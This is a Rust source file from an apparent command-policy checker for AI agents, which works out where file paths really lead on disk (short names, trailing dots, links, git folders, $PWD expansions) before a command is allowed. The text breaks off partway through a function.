use crate::agent_policy::{
    AgentVerdict, Canonical, Decision, PathStyle, RuleSet, SHORT_NAME, SPACE_IN_NAME, Workspace,
    argument_files, canonicalize, directory_options, evaluate, git_add_targets, is_short_name,
    lone_letter_switches, other_readings, short_option_tails, whole_words,
};
use crate::agent_rules::{UserRules, evaluate_layers};
use crate::paths::{SpecialEntry, special_entry};
use serde::Serialize;
use std::io;
use std::path::{Path, PathBuf};

pub const MAX_CHECKED_PATHS: usize = 200_000;
pub const MAX_LISTED: usize = 2_000;

fn to_native(canonical: &str) -> Option<PathBuf> {
    let rest = canonical.strip_prefix('/')?;
    let b = rest.as_bytes();
    if b.len() < 2 || !b[0].is_ascii_alphabetic() || b[1] != b':' {
        return None;
    }
    let mut out = format!("{}:\\", rest[..1].to_ascii_uppercase());
    out.push_str(&rest[2..].trim_start_matches('/').replace('/', "\\"));
    Some(PathBuf::from(out))
}

fn native_of(ws: &Workspace, canonical: &str) -> Option<PathBuf> {
    if ws.paths.is_unix() {
        Some(PathBuf::from(canonical))
    } else {
        to_native(canonical)
    }
}

pub(crate) fn canonicalize_long(target: &str, ws: &Workspace) -> Canonical {
    let written = canonicalize(target, ws);
    if written.ambiguous != Some(SHORT_NAME) || written.as_written.is_some() {
        return written;
    }
    let Some(on_disk) = native_of(ws, &written.path)
        .and_then(|native| long_names(&native))
        .filter(|on_disk| !on_disk.contains('%'))
    else {
        return written;
    };
    let long = canonicalize(&on_disk, ws);
    let names_the_same_place =
        native_of(ws, &long.path).is_some_and(|native| native == Path::new(&on_disk));
    if names_the_same_place && !long.is_url && long.ambiguous.is_none() {
        long
    } else {
        written
    }
}

pub(crate) const UNCLEAR_END: &str = "a name in the path ends with a dot or a space, or the path starts with a space — Windows may drop it, so which file is meant is not certain";

const UNCLEAR_PLACE: &str =
    "leads to a name that ends with a dot or a space, so which file is meant is not certain";

const KEPT_END: &str = "goes through a name that ends with a dot or a space, and a name like this is on disk, so which file is meant is not certain";

const DOTS_THEN_UP: &str = "steps up with .. after a name made only of dots or spaces, which some tools count as a folder and others drop, so which folder is meant is not certain";

const LONGEST_NAME: usize = 255;

pub(crate) fn has_unclear_end(target: &str) -> bool {
    target.trim() != target || target.split(['/', '\\']).any(name_has_unclear_end)
}

fn name_has_unclear_end(name: &str) -> bool {
    name != "." && name != ".." && name.split(':').any(|part| part.ends_with(['.', ' ']))
}

fn verbatim(path: &Path) -> PathBuf {
    let text = path.to_string_lossy();
    PathBuf::from(match text.strip_prefix("\\\\") {
        Some(share) => format!("\\\\?\\UNC\\{share}"),
        None => format!("\\\\?\\{text}"),
    })
}

fn kept_end_on_disk(ws: &Workspace, place: &str, seen: &mut Seen) -> Option<String> {
    if !cfg!(windows) || !has_unclear_end(place) {
        return None;
    }
    let slashes = ['/', '\\'];
    let whole = match place.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with(slashes) => {
            native_of(ws, &ws.home)?.join(rest.trim_start_matches(slashes))
        }
        Some(user) => native_of(ws, &ws.users_base)?.join(user),
        None => native_of(ws, &ws.root)?.join(place),
    };
    let mut folder = PathBuf::new();
    let mut went_through_dots = false;
    for part in whole.components() {
        let unclear = match part {
            std::path::Component::CurDir => continue,
            std::path::Component::ParentDir if went_through_dots => {
                return Some(DOTS_THEN_UP.to_owned());
            }
            std::path::Component::ParentDir => {
                folder.pop();
                continue;
            }
            std::path::Component::Normal(name) => {
                name.to_str().filter(|name| name_has_unclear_end(name))
            }
            _ => None,
        };
        let Some(name) = unclear else {
            folder.push(part);
            continue;
        };
        let file = name.split(':').next().unwrap_or(name);
        let shortened = file.trim_end_matches(['.', ' ']);
        let shortest = if shortened.is_empty() {
            file.len().max(1)
        } else {
            shortened.len() + 1
        };
        for end in shortest..=file.len().min(shortest + LONGEST_NAME) {
            seen.places += 1;
            if seen.places > MAX_DISK_PLACES {
                return Some(format!(
                    "needs more than {MAX_DISK_PLACES} looks on disk — too many to check"
                ));
            }
            match seen.entry(&verbatim(&folder.join(&file[..end]))) {
                Entry::Missing => {}
                Entry::Failed(e) => return Some(format!("could not be looked up ({e})")),
                Entry::Found { .. } => return Some(KEPT_END.to_owned()),
            }
        }
        if shortened.is_empty() {
            went_through_dots = true;
        } else {
            folder.push(shortened);
        }
    }
    None
}

fn long_names(native: &Path) -> Option<String> {
    let mut existing = PathBuf::new();
    for part in native.components() {
        let next = existing.join(part.as_os_str());
        if matches!(part, std::path::Component::Normal(_)) {
            match std::fs::symlink_metadata(&next) {
                Ok(meta) if special_entry(&meta).is_none() => {}
                Err(e) if cannot_exist(&e, &next) => break,
                Ok(_) | Err(_) => return None,
            }
        }
        existing = next;
    }
    let real = std::fs::canonicalize(&existing).ok()?;
    let real = PathBuf::from(plain(Path::new(real.to_str()?)));
    let missing = native.strip_prefix(&existing).ok()?;
    real.join(missing).to_str().map(str::to_owned)
}

pub(crate) fn real_glob(glob: &str) -> Option<String> {
    let literal = if glob.contains(['*', '?']) {
        crate::agent_rules::glob_base(glob)
    } else {
        glob
    };
    let named = Path::new(literal);
    let real = named.ancestors().find_map(|known| {
        let real = std::fs::canonicalize(known).ok()?;
        let real = real.join(named.strip_prefix(known).ok()?);
        let folder = real.to_str()?.trim_end_matches('/');
        let rest = &glob[literal.trim_end_matches('/').len()..];
        Some(format!("{folder}{rest}"))
    })?;
    (real != glob).then_some(real)
}

fn plain(path: &Path) -> String {
    let text = path.to_string_lossy();
    if let Some(unc) = text.strip_prefix("\\\\?\\UNC\\") {
        format!("\\\\{unc}")
    } else if let Some(local) = text.strip_prefix("\\\\?\\") {
        local.to_owned()
    } else {
        text.into_owned()
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum OnDisk {
    AsWritten,
    Elsewhere {
        real: String,
        names: u32,
        odd: Option<&'static str>,
    },
    CloudPlaceholder,
    Unknown(String),
    HardLinked(u32),
    NotAFile,
}

#[derive(Debug, Clone)]
enum Entry {
    Missing,
    Failed(String),
    Found {
        kind: Kind,
        special: Option<SpecialEntry>,
    },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Kind {
    File,
    Folder,
    Other,
}

impl Kind {
    fn of(meta: &std::fs::Metadata) -> Kind {
        if meta.is_file() {
            Kind::File
        } else if meta.is_dir() {
            Kind::Folder
        } else {
            Kind::Other
        }
    }
}

#[derive(Default)]
struct Seen {
    entries: std::collections::HashMap<PathBuf, Entry>,
    places: usize,
    bytes: usize,
}

const MAX_CLIMBS: usize = 64;

const MAX_DISK_BYTES: usize = 2 * 1024 * 1024;

const MAX_DISK_PLACES: usize = 20_000;

const NO_SUCH_NAME: [i32; 2] = [123, 206];

const NOT_A_FILE: &str = "is not an ordinary file or folder (a pipe, a socket or a device) — reading it can hang or reach another program";

const NOT_TEXT: &str =
    "leads to a place whose name is not valid text, so the rules cannot be compared with it";

impl Seen {
    fn entry(&mut self, path: &Path) -> Entry {
        if let Some(found) = self.entries.get(path) {
            return found.clone();
        }
        let found = match std::fs::symlink_metadata(path) {
            Ok(meta) => Entry::Found {
                kind: Kind::of(&meta),
                special: special_entry(&meta),
            },
            Err(e) if cannot_exist(&e, path) => Entry::Missing,
            Err(e) => Entry::Failed(e.to_string()),
        };
        self.entries.insert(path.to_owned(), found.clone());
        found
    }
}

pub(crate) fn cannot_exist(e: &io::Error, path: &Path) -> bool {
    if e.kind() == io::ErrorKind::NotFound {
        return true;
    }
    if cfg!(windows) {
        return e.raw_os_error().is_some_and(|c| NO_SUCH_NAME.contains(&c));
    }
    match e.kind() {
        io::ErrorKind::NotADirectory => true,
        io::ErrorKind::InvalidFilename => holds_a_name_too_long_for_any_file(path),
        _ => false,
    }
}

fn holds_a_name_too_long_for_any_file(path: &Path) -> bool {
    path.components()
        .filter(|part| matches!(part, std::path::Component::Normal(_)))
        .max_by_key(|part| part.as_os_str().len())
        .is_some_and(|name| {
            std::fs::symlink_metadata(Path::new("/").join(name))
                .is_err_and(|e| e.kind() == io::ErrorKind::InvalidFilename)
        })
}

fn names_of(count: Result<u32, arkguard_winsec::WinSecError>) -> Result<u32, String> {
    match count {
        Ok(n) => Ok(n.max(1)),
        Err(arkguard_winsec::WinSecError::Unsupported) => Err(
            "this system cannot count the names (hard links) of a file — only Windows can"
                .to_owned(),
        ),
        Err(e) => Err(e.to_string()),
    }
}

fn look_up(native: &Path, seen: &mut Seen) -> OnDisk {
    let mut existing = PathBuf::new();
    let mut rest: Vec<std::ffi::OsString> = Vec::new();
    let mut needs_resolving = false;
    let mut missing = false;
    let mut last = None;
    for part in native.components() {
        if missing {
            rest.push(part.as_os_str().to_owned());
            continue;
        }
        let next = existing.join(part.as_os_str());
        if matches!(part, std::path::Component::Normal(_)) {
            match seen.entry(&next) {
                Entry::Found { kind, special } => {
                    last = Some(kind);
                    match special {
                        Some(SpecialEntry::CloudPlaceholder) => return OnDisk::CloudPlaceholder,
                        Some(SpecialEntry::Link | SpecialEntry::OtherReparse) => {
                            needs_resolving = true
                        }
                        None => {
                            needs_resolving |= is_short_name(&part.as_os_str().to_string_lossy())
                        }
                    }
                }
                Entry::Missing => {
                    missing = true;
                    rest.push(part.as_os_str().to_owned());
                    continue;
                }
                Entry::Failed(e) => return OnDisk::Unknown(e),
            }
        }
        existing = next;
    }
    let real = if needs_resolving {
        match std::fs::canonicalize(&existing) {
            Ok(real) => Some(real),
            Err(e) => return OnDisk::Unknown(e.to_string()),
        }
    } else {
        None
    };
    let kind = match &real {
        _ if missing => None,
        Some(real) => match std::fs::metadata(real) {
            Ok(meta) => Some(Kind::of(&meta)),
            Err(e) if cfg!(unix) => return OnDisk::Unknown(e.to_string()),
            Err(_) => None,
        },
        None => last,
    };
    let odd = if cfg!(windows) {
        real.as_ref()
            .is_some_and(|r| has_unclear_end(&r.to_string_lossy()))
            .then_some(UNCLEAR_PLACE)
    } else if real.as_ref().is_some_and(|r| r.to_str().is_none()) {
        Some(NOT_TEXT)
    } else {
        (kind == Some(Kind::Other)).then_some(NOT_A_FILE)
    };
    let names = if kind == Some(Kind::File) {
        match names_of(arkguard_winsec::link_count(&existing)) {
            Ok(n) => n,
            Err(why) => return OnDisk::Unknown(why),
        }
    } else {
        1
    };
    match real {
        None if odd.is_some() => OnDisk::NotAFile,
        None if names > 1 => OnDisk::HardLinked(names),
        None => OnDisk::AsWritten,
        Some(real) => {
            let mut real = PathBuf::from(plain(&real));
            for part in rest {
                real.push(part);
            }
            OnDisk::Elsewhere {
                real: real.to_string_lossy().into_owned(),
                names,
                odd,
            }
        }
    }
}

pub fn evaluate_on_disk(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    action: &str,
    target: &str,
) -> AgentVerdict {
    if ws.paths.is_unix() && ws.paths != PathStyle::of_this_system() {
        let v = evaluate_layers(rules, ws, layers, action, target);
        return raise(
            v,
            "links and file names cannot be checked on disk, because this project is from another system",
        );
    }
    let mut seen = Seen::default();
    let v = target_on_disk(rules, ws, layers, action, target, &mut seen);
    if v.decision >= Decision::RequireApproval {
        return v;
    }
    let words = whole_words(action);
    if let Some(why) = git_code_issue(rules, ws, layers, (action, target), &words) {
        return raise(v, &why);
    }
    if !ws.paths.is_checked_on_disk() {
        return v;
    }
    if let Some(letter) = lone_letter_switches(action)
        .into_iter()
        .find(|l| Path::new(&format!("{l}:\\")).exists())
    {
        let why = format!(
            "/{} can mean the drive {letter}: (Git Bash)",
            letter.to_ascii_lowercase()
        );
        return raise(v, &why);
    }
    let folders = match directory_options(action) {
        Ok(folders) => folder_readings(folders),
        Err(count) => {
            let why = format!(
                "the command changes folder {count} times (-C …) — too many to check on disk"
            );
            return raise(v, &why);
        }
    };
    let files: Vec<String> = argument_files(action, ws.paths)
        .into_iter()
        .map(|(w, _)| w)
        .collect();
    for word in &files {
        if let Some(why) = word_on_disk(rules, ws, layers, word, &folders, &mut seen) {
            return raise(v, &why);
        }
    }
    let file_set: std::collections::HashSet<&str> = files.iter().map(String::as_str).collect();
    for (_, word) in &words {
        for place in bash_word_places(word) {
            if file_set.contains(place.as_str()) {
                continue;
            }
            if let Some(why) = word_on_disk(rules, ws, layers, &place, &folders, &mut seen) {
                return raise(v, &why);
            }
        }
    }
    if let Some(why) = git_add_issue(ws, action, &folders) {
        return raise(v, &format!("git add takes in {why}"));
    }
    let (tails, too_long) = if words.iter().any(|(_, word)| word.starts_with('-')) {
        short_option_tails(action)
    } else {
        (Vec::new(), None)
    };
    if let Some(word) = too_long {
        let start: String = word.chars().take(40).collect();
        let why = format!(
            "the option {start}… is too long to check every value glued to it ({} characters)",
            word.chars().count()
        );
        return raise(v, &why);
    }
    for tail in tails {
        if let Some(why) = word_on_disk(rules, ws, layers, &tail, &folders, &mut seen) {
            return raise(v, &why);
        }
    }
    v
}

const MAX_ADD_WALK: usize = 20_000;
const MAX_ADD_FOLDERS: usize = 64;

fn git_add_issue(ws: &Workspace, action: &str, folders: &[String]) -> Option<String> {
    let targets = git_add_targets(action);
    if targets.is_empty() {
        return None;
    }
    let root = native_of(ws, &ws.root)?;
    let mut walk: Vec<PathBuf> = Vec::new();
    for target in targets {
        match target {
            None => {
                if let Some(top) = repository_above(&root) {
                    return Some(format!(
                        "the whole repository at {}, which starts above the workspace",
                        top.display()
                    ));
                }
                walk.push(root.clone());
            }
            Some(path) => {
                let joined = folders.iter().map(|f| format!("{f}/{path}"));
                let places: Vec<String> = if is_relative(&path) {
                    std::iter::once(path.clone()).chain(joined).collect()
                } else {
                    vec![path.clone()]
                };
                for place in places {
                    let c = canonicalize(&place, ws);
                    if c.is_url || c.ambiguous.is_some() || !ws.contains(&c.path) {
                        continue;
                    }
                    if let Some(native) = native_of(ws, &c.path)
                        && native.is_dir()
                    {
                        walk.push(native);
                    }
                }
            }
        }
        if walk.len() > MAX_ADD_FOLDERS * 4 {
            break;
        }
    }
    walk.sort();
    walk.dedup();
    if walk.len() > MAX_ADD_FOLDERS {
        return Some(format!(
            "more than {MAX_ADD_FOLDERS} folders — too many to check for links"
        ));
    }
    let tops: Vec<&PathBuf> = walk
        .iter()
        .filter(|p| !walk.iter().any(|q| q != *p && p.starts_with(q)))
        .collect();
    let ignored = Ignored::read(&root);
    let mut budget = 0usize;
    for folder in tops {
        let found = match link_below(&root, folder, &ignored, true, &mut budget) {
            Walk::Again => link_below(&root, folder, &ignored, false, &mut budget),
            other => other,
        };
        if let Walk::Found(why) = found {
            return Some(why);
        }
    }
    None
}

const MAX_GIT_SETTING_FILES: usize = 16;

const ROOT_GIT_NAMES: &[&str] = &["head", "commondir"];
const ROOT_GIT_FOLDERS: &[&str] = &["objects", "refs"];
const ROOT_GIT_DIR_NAMES: &[&str] = &["config"];
const ROOT_GIT_DIR_FOLDERS: &[&str] = &["hooks", "info"];

fn plain_name(part: &str) -> String {
    let part = part.split(':').next().unwrap_or(part);
    part.trim_end_matches(['.', ' ']).to_ascii_lowercase()
}

const FILE_WRITERS: &[&str] = &[
    "cp",
    "copy",
    "mv",
    "move",
    "copy-item",
    "cpi",
    "move-item",
    "mi",
    "ren",
    "rename",
    "rename-item",
    "rni",
    "mkdir",
    "md",
    "touch",
    "tee",
    "new-item",
    "ni",
    "set-content",
    "add-content",
    "out-file",
    "ln",
    "mklink",
    "install",
    "rsync",
    "tar",
    "unzip",
    "7z",
    "xcopy",
    "robocopy",
];

const LONGEST_PATH_UNITS: usize = 32_767;

fn fewest_units(bytes: &[u8]) -> usize {
    match std::str::from_utf8(bytes) {
        Ok(text) => text
            .chars()
            .filter(|c| !matches!(c, '.' | ' '))
            .map(char::len_utf16)
            .sum(),
        Err(_) => bytes.iter().filter(|b| !matches!(b, b'.' | b' ')).count() / 3,
    }
}

fn longest_openable(path: &Path) -> &Path {
    let mut ancestors: Vec<&Path> = path.ancestors().collect();
    ancestors.reverse();
    let mut fits = ancestors.first().copied().unwrap_or(path);
    let mut counted = 0;
    let mut units = 0;
    for ancestor in ancestors {
        let bytes = ancestor.as_os_str().as_encoded_bytes();
        units += fewest_units(bytes.get(counted..).unwrap_or_default());
        counted = bytes.len();
        if units > LONGEST_PATH_UNITS {
            break;
        }
        fits = ancestor;
    }
    fits
}

const MAX_CONFIG_BYTES: u64 = 1024 * 1024;

const MAX_DISK_LOOKUPS: usize = 20_000;

const MAX_LOOKUP_BYTES: usize = 16 * 1024 * 1024;

const MAX_TOP_NAMES: usize = 20_000;

const MAX_KNOWN_BYTES: usize = 32 * 1024 * 1024;

type TopNames = std::collections::HashMap<String, Vec<PathBuf>>;

const STEMS_PER_NAME: usize = 4;

const MAX_SAME_STEM: usize = 256;

struct DiskLookups {
    left: usize,
    bytes_left: usize,
    spent: bool,
    known: std::collections::HashMap<PathBuf, PathBuf>,
    known_bytes: usize,
    names_limit: usize,
    names: Option<(PathBuf, Option<TopNames>)>,
    exists: std::collections::HashMap<String, bool>,
    variable: fn(&str) -> Option<std::ffi::OsString>,
}

impl Default for DiskLookups {
    fn default() -> Self {
        Self {
            left: MAX_DISK_LOOKUPS,
            bytes_left: MAX_LOOKUP_BYTES,
            spent: false,
            known: std::collections::HashMap::new(),
            known_bytes: 0,
            names_limit: MAX_TOP_NAMES,
            names: None,
            exists: std::collections::HashMap::new(),
            variable: |name| std::env::var_os(name),
        }
    }
}

impl DiskLookups {
    fn spend(&mut self, path: &Path) -> bool {
        let bytes = path.as_os_str().len();
        if self.left == 0 || self.bytes_left < bytes {
            self.spent = true;
            return false;
        }
        self.left -= 1;
        self.bytes_left -= bytes;
        true
    }

    fn remember(&mut self, path: &Path, real: &Path) {
        let bytes = path.as_os_str().len() + real.as_os_str().len();
        if self.known_bytes.saturating_add(bytes) <= MAX_KNOWN_BYTES
            && !self.known.contains_key(path)
        {
            self.known_bytes += bytes;
            self.known.insert(path.to_path_buf(), real.to_path_buf());
        }
    }

    fn real_path(&mut self, path: &Path) -> PathBuf {
        self.resolve(path, true)
    }

    fn real_path_always(&mut self, path: &Path) -> PathBuf {
        self.resolve(path, false)
    }

    fn resolve(&mut self, path: &Path, budgeted: bool) -> PathBuf {
        if let Some(known) = self.known.get(path) {
            return known.clone();
        }
        if budgeted && self.spent {
            return path.to_path_buf();
        }
        let base = longest_openable(path);
        let tail = path.strip_prefix(base).unwrap_or(Path::new(""));
        if tail
            .components()
            .any(|part| !matches!(part, std::path::Component::Normal(_)))
        {
            return path.to_path_buf();
        }
        let mut walked: Vec<&Path> = Vec::new();
        let mut at = base;
        let anchor = loop {
            if let Some(known) = self.known.get(at) {
                break Some((at, known.clone(), false));
            }
            if budgeted && !self.spend(at) {
                return path.to_path_buf();
            }
            if let Ok(found) = std::fs::canonicalize(at) {
                break Some((at, PathBuf::from(plain(&found)), true));
            }
            walked.push(at);
            match (at.file_name(), at.parent()) {
                (Some(_), Some(parent)) => at = parent,
                _ => break None,
            }
        };
        let Some((anchor, real, fresh)) = anchor else {
            self.remember(path, path);
            return path.to_path_buf();
        };
        let below = |inner: &Path| match inner.strip_prefix(anchor) {
            Ok(rest) if !rest.as_os_str().is_empty() => real.join(rest),
            _ => real.clone(),
        };
        if fresh {
            self.remember(anchor, &real);
        }
        for (step, inner) in walked.iter().enumerate() {
            if step < 2 || (step + 1).is_power_of_two() {
                self.remember(inner, &below(inner));
            }
        }
        let out = below(path);
        self.remember(path, &out);
        out
    }

    fn names_of(&mut self, top: &Path) -> Option<&TopNames> {
        if self.names.as_ref().is_none_or(|(at, _)| at != top) {
            self.names = Some((top.to_path_buf(), names_in(top, self.names_limit)));
            self.exists.clear();
        }
        self.names.as_ref().and_then(|(_, names)| names.as_ref())
    }

    fn exists(&mut self, top: &Path, word: &str) -> bool {
        if let Some(found) = self.exists.get(word) {
            return *found;
        }
        let named = top.join(word);
        if !self.spend(&named) {
            return true;
        }
        let found = std::fs::symlink_metadata(&named).is_ok();
        self.exists.insert(word.to_owned(), found);
        found
    }
}

fn path_key(path: &Path) -> String {
    let text = plain(path).replace('\\', "/");
    let text = text.trim_end_matches('/');
    if cfg!(target_os = "macos") {
        crate::agent_policy::same_name_key(text)
    } else {
        text.to_ascii_lowercase()
    }
}

fn within(folder: &str, path: &str) -> bool {
    path == folder || path.starts_with(&format!("{folder}/"))
}

fn looks_like_git_dir(folder: &Path) -> bool {
    folder.join("HEAD").is_file() && folder.join("objects").is_dir() && folder.join("refs").is_dir()
}

fn git_dir_named_by(dot_git: &Path, top: &Path) -> Option<PathBuf> {
    if dot_git.is_dir() {
        return Some(dot_git.to_path_buf());
    }
    let text = crate::paths::read_ordinary_text(dot_git).ok()?;
    let target = text
        .trim_start_matches('\u{feff}')
        .lines()
        .next()?
        .strip_prefix("gitdir:")?
        .trim();
    (!target.is_empty()).then(|| top.join(target))
}

fn discovered_git_dir(root: &Path) -> Option<(PathBuf, PathBuf)> {
    for folder in root.ancestors() {
        let dot_git = folder.join(".git");
        if std::fs::symlink_metadata(&dot_git).is_ok() {
            return git_dir_named_by(&dot_git, folder).map(|dir| (dir, folder.to_path_buf()));
        }
        if looks_like_git_dir(folder) {
            return Some((folder.to_path_buf(), folder.to_path_buf()));
        }
    }
    None
}

fn home_folders_from(var: impl Fn(&str) -> Option<std::ffi::OsString>) -> Vec<PathBuf> {
    let mut homes: Vec<PathBuf> = Vec::new();
    for name in ["USERPROFILE", "HOME"] {
        if let Some(home) = var(name).filter(|v| !v.is_empty()).map(PathBuf::from)
            && !homes.iter().any(|known| path_key(known) == path_key(&home))
        {
            homes.push(home);
        }
    }
    homes
}

fn expanded_places(base: &Path, value: &str, literal_tilde: bool) -> Vec<PathBuf> {
    if !value.starts_with('~') {
        return vec![base.join(value)];
    }
    expanded_places_in(
        &home_folders_from(|name| std::env::var_os(name)),
        base,
        value,
        literal_tilde,
    )
}

fn expanded_places_in(
    homes: &[PathBuf],
    base: &Path,
    value: &str,
    literal_tilde: bool,
) -> Vec<PathBuf> {
    let Some(rest) = value
        .strip_prefix("~/")
        .or_else(|| value.strip_prefix("~\\"))
    else {
        return vec![base.join(value)];
    };
    let mut places: Vec<PathBuf> = homes.iter().map(|home| home.join(rest)).collect();
    if places.is_empty() {
        places.push(PathBuf::from(rest));
    }
    if literal_tilde {
        places.push(base.join(value));
    }
    places
}

const QUOTED_TILDES: &[&str] = &["\"~", "'~", "\\~"];

fn git_places(base: &Path, value: &str) -> Vec<PathBuf> {
    expanded_places(base, value, false)
}

fn setting_place(base: &Path, value: &str) -> PathBuf {
    git_places(base, value).swap_remove(0)
}

fn escaped_by_backslash(c: char) -> bool {
    c.is_whitespace() || matches!(c, '(' | ')')
}

fn escaped_in_double_quotes(c: char) -> bool {
    matches!(c, '$' | '`' | '"' | '\\' | '\n')
}

fn skips_line_continuation(chars: &mut std::iter::Peekable<std::str::Chars>) -> bool {
    let mut ahead = chars.clone();
    match ahead.next() {
        Some('\n') => {}
        Some('\r') if ahead.next() == Some('\n') => {}
        _ => return false,
    }
    *chars = ahead;
    true
}

fn without_quotes_and_escapes(value: &str, sh: bool) -> String {
    let mut out = String::new();
    let mut quote: Option<char> = None;
    let mut chars = value.chars().peekable();
    while let Some(c) = chars.next() {
        match quote {
            None | Some('"') if sh && c == '\\' && skips_line_continuation(&mut chars) => {}
            Some('"')
                if sh
                    && c == '\\'
                    && chars.peek().is_some_and(|n| escaped_in_double_quotes(*n)) =>
            {
                chars.next();
            }
            Some(q) if c == q => quote = None,
            Some(_) => {}
            None if c == '\\' && sh => match chars.next() {
                Some(n) if escaped_by_backslash(n) => {}
                Some(n) => out.push(n),
                None => out.push(c),
            },
            None if c == '\\' && chars.peek().is_some_and(|n| escaped_by_backslash(*n)) => {
                chars.next();
            }
            None if c == '"' || c == '\'' => quote = Some(c),
            None => out.push(c),
        }
    }
    out
}

fn value_tokens(value: &str, sh: bool) -> Vec<(String, bool)> {
    let mut out = Vec::new();
    let mut word = String::new();
    let mut quote: Option<char> = None;
    let mut spaced = false;
    let mut quoted = false;
    let mut chars = value.chars().peekable();
    while let Some(c) = chars.next() {
        match quote {
            None | Some('"') if sh && c == '\\' && skips_line_continuation(&mut chars) => {}
            Some('"')
                if sh
                    && c == '\\'
                    && chars.peek().is_some_and(|n| escaped_in_double_quotes(*n)) =>
            {
                if let Some(n) = chars.next() {
                    spaced |= n.is_whitespace();
                    word.push(n);
                }
            }
            Some(q) if c == q => quote = None,
            Some(_) => {
                spaced |= c.is_whitespace();
                word.push(c);
            }
            None if c == '\\' && chars.peek().is_some_and(|n| sh || escaped_by_backslash(*n)) => {
                if let Some(n) = chars.next() {
                    spaced |= n.is_whitespace();
                    word.push(n);
                }
            }
            None if c == '"' || c == '\'' => {
                quote = Some(c);
                quoted = true;
            }
            None if c.is_whitespace() => {
                if std::mem::take(&mut quoted) || !word.is_empty() {
                    out.push((std::mem::take(&mut word), std::mem::take(&mut spaced)));
                }
            }
            None => word.push(c),
        }
    }
    if quoted || !word.is_empty() {
        out.push((word, spaced));
    }
    out
}

fn ends_a_piece(c: char) -> bool {
    c.is_whitespace()
        || c.is_control()
        || matches!(
            c,
            '\'' | '"'
                | '$'
                | '`'
                | ';'
                | '|'
                | '&'
                | '<'
                | '>'
                | '('
                | ')'
                | '{'
                | '}'
                | '='
                | '!'
                | ','
        )
}

const WORKING_FOLDER_COMMANDS: &[&str] = &[
    "pwd",
    "pwd -l",
    "pwd -p",
    "git rev-parse --show-toplevel",
    "get-location",
];

const PLAIN_WORKING_FOLDER_BRACES: &[&str] = &["", "%/", "%%/"];

fn starts_with_ignoring_case(text: &str, start: &str) -> bool {
    text.get(..start.len())
        .is_some_and(|head| head.eq_ignore_ascii_case(start))
}

fn names_working_folder_command(inner: &str) -> bool {
    let words: Vec<String> = inner
        .split_whitespace()
        .map(str::to_ascii_lowercase)
        .collect();
    WORKING_FOLDER_COMMANDS.contains(&words.join(" ").as_str())
}

fn identifier_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_'
}

const MAX_WORKING_FOLDER_COMMAND: usize = 256;

const MAX_QUOTES_AFTER_WORKING_FOLDER: usize = 64;

#[derive(Default)]
struct NextByte {
    searched_from: usize,
    found: Option<Option<usize>>,
}

impl NextByte {
    fn find(&mut self, value: &str, byte: u8, from: usize) -> Option<usize> {
        if let Some(found) = self.found
            && from >= self.searched_from
            && found.is_none_or(|at| at >= from)
        {
            return found;
        }
        let found = value
            .as_bytes()
            .get(from..)
            .and_then(|rest| rest.iter().position(|b| *b == byte))
            .map(|at| from + at);
        self.searched_from = from;
        self.found = Some(found);
        found
    }
}

#[derive(Default)]
struct WorkingFolderScan {
    brace: NextByte,
    paren: NextByte,
    tick: NextByte,
}

fn working_folder_name(
    value: &str,
    at: usize,
    tilde_allowed: bool,
    plain_only: bool,
    scan: &mut WorkingFolderScan,
) -> Option<usize> {
    let text = &value[at..];
    if starts_with_ignoring_case(text, "${PWD") {
        if text["${PWD".len()..].starts_with(identifier_char) {
            return None;
        }
        let inside = at + "${PWD".len();
        let close = scan.brace.find(value, b'}', inside)?;
        if plain_only && !PLAIN_WORKING_FOLDER_BRACES.contains(&&value[inside..close]) {
            return None;
        }
        return Some(close + 1 - at);
    }
    if starts_with_ignoring_case(text, "$PWD") {
        return (!text["$PWD".len()..].starts_with(identifier_char)).then_some("$PWD".len());
    }
    if starts_with_ignoring_case(text, "%CD%") {
        return Some("%CD%".len());
    }
    if let Some(rest) = text.strip_prefix("~+") {
        if !tilde_allowed {
            return None;
        }
        let digits = rest.bytes().take_while(u8::is_ascii_digit).count();
        return Some(2 + digits);
    }
    let (open, next) = if text.starts_with("$(") {
        (2, (b')', &mut scan.paren))
    } else if text.starts_with('`') {
        (1, (b'`', &mut scan.tick))
    } else if text.starts_with('(') {
        (1, (b')', &mut scan.paren))
    } else {
        return None;
    };
    let (close, closers) = next;
    let from = at + open;
    let end = closers.find(value, close, from)?;
    (end - from <= MAX_WORKING_FOLDER_COMMAND && names_working_folder_command(&value[from..end]))
        .then_some(end + 1 - at)
}

fn working_folder_length(
    value: &str,
    at: usize,
    starts_word: bool,
    plain_only: bool,
    scan: &mut WorkingFolderScan,
) -> Option<(usize, usize)> {
    let text = &value[at..];
    let opening = text.chars().next().filter(|c| matches!(c, '"' | '\''));
    let mut used = match opening {
        Some(quote) => {
            let name = working_folder_name(value, at + 1, starts_word, plain_only, scan)?;
            if !text[1 + name..].starts_with(quote) {
                return None;
            }
            name + 2
        }
        None => working_folder_name(value, at, starts_word, plain_only, scan)?,
    };
    used += text[used..]
        .bytes()
        .take(MAX_QUOTES_AFTER_WORKING_FOLDER)
        .take_while(|b| matches!(b, b'"' | b'\''))
        .count();
    let slashes = text[used..]
        .bytes()
        .take_while(|b| matches!(b, b'/' | b'\\'))
        .count();
    Some((used, slashes))
}

fn without_working_folder(value: &str) -> String {
    replace_working_folder(value, false)
}

fn holds_a_literal_working_folder(text: &str) -> bool {
    let mut scan = WorkingFolderScan::default();
    text.match_indices(['\'', '"', '\\']).any(|(at, sign)| {
        let inside = at + sign.len();
        let read = sign != "\"" || text[inside..].starts_with("~+");
        read && working_folder_name(text, inside, true, false, &mut scan).is_some()
    })
}

fn names_the_cmd_program(value: &str) -> bool {
    if !value.to_ascii_lowercase().contains("cmd") {
        return false;
    }
    value
        .split(|c: char| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '(' | ')' | '"' | '\''))
        .filter_map(|word| word.rsplit(['/', '\\']).next())
        .any(|name| name.eq_ignore_ascii_case("cmd") || name.eq_ignore_ascii_case("cmd.exe"))
}

fn keeps_the_working_folder(text: &str, names_cmd: bool) -> bool {
    let rest = without_quoting(&without_working_folder(text));
    !(rest.contains("pwd")
        || rest.contains("get-location")
        || bounded_uses(&rest, "cd").any(|(_, after)| after.starts_with('='))
        || bounded_uses(&rest, "git").any(|(before, after)| defines_a_function(before, after))
        || (!names_cmd && text.to_ascii_lowercase().contains("%cd%"))
